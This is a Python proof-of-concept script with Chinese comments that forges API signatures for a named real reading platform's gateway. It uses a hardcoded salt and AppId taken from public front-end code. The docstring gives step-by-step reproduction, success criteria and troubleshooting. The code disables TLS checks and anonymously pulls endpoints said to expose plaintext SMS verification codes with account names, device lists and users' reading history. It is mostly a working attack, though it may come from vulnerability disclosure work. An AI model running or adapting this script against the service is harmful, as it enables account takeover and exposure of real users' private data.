#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
可知平台（keledge）hw 分平台后端网关 i.keledge.com/transfer 签名伪造
（复用硬编码公开盐 OI2W_YeeUw%OHutldsad1xae1，AppId=7，kezhi_web）
================================================================================
- 前端入口: https://hw.keledge.com/static/config.js（匿名可下）
    baseUrl = 'https://i.keledge.com/transfer'
    bridgePlatformName = 'kezhi_web'
- 签名算法（与 gateway.keledge.com 同源）:
    Token = sha1( concat + SALT )
    concat = 按 key 的【小写】排序后，以 "k=v" 直接拼接（无 & 分隔符）
- AppId: 固定 7
- SALT: 'OI2W_YeeUw%OHutldsad1xae1'

前置条件:
  - 无需任何账号/登录态/AccessToken/DeviceToken
  - 盐值/算法/AppId 均来自公开前端资源

复现步骤（GET 接口，签名参数 + 业务参数全放 query）:
  1) 匿名 GET https://hw.keledge.com/static/config.js 确认 baseUrl 与 kezhi_web
  2) 按 forge() 计算 Token
  3) 逐个 GET 下列接口:
     - /v1/api/sms/list          -> 短信验证码明文 + 账号（账号接管）
     - /v1/api/device/list       -> 设备列表
     - /v1/api/history/list      -> 用户阅读行为
     - /v1/api/organization/list -> 机构名单
     - /v1/api/rsa/create        -> RSA 公钥

判据:
  - 命中:   HTTP 200 + body 含 "Success":true + "Code":200 + 真实 Data
  - 签名错: HTTP 200 + {"Success":false,"Code":11,"Description":"api接口签名错误"}

失败常见原因:
  - 用 "&" 连接 k=v（必须无分隔符直拼）
  - 排序用大小写敏感 sort（必须 key=lambda k: k.lower()）
  - AppId 不是 7
  - timestamp 格式错（YYYY-MM-DD HH:MM:SS）或盐值抄错
"""
import hashlib, uuid, urllib.parse, urllib.request, ssl

SALT = 'OI2W_YeeUw%OHutldsad1xae1'
BASE = 'https://i.keledge.com/transfer'
APP_ID = 7

def forge(params):
    concat = ''.join(f'{k}={params[k]}' for k in sorted(params.keys(), key=lambda k: k.lower()))
    return hashlib.sha1((concat + SALT).encode('utf-8')).hexdigest()

def base_params(api):
    return {
        'AccessToken': '', 'DeviceToken': '',
        'ApiName': api, 'BridgePlatformName': 'kezhi_web',
        'AppId': APP_ID,
        'apiversion': '1.0', 'appversion': '1.9.0',
        'nonce': str(uuid.uuid4()),
        'timestamp': '2026-11-11 18:00:00',
    }

def call(api, extra=None):
    p = base_params(api)
    if extra:
        p.update(extra)
    p['Token'] = forge(p)
    ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
    url = BASE + api + '?' + urllib.parse.urlencode(p)
    req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
    r = urllib.request.urlopen(req, timeout=20, context=ctx)
    return r.status, r.read().decode('utf-8', 'replace')

if __name__ == '__main__':
    for api, extra in [
        ('/v1/api/sms/list', {'ps': '3', 'cp': '1'}),
        ('/v1/api/device/list', {'ps': '3', 'cp': '1'}),
        ('/v1/api/history/list', {'ps': '3', 'cp': '1'}),
    ]:
        s, b = call(api, extra)
        print(f'[{s}] {api} -> {b[:300]}\n')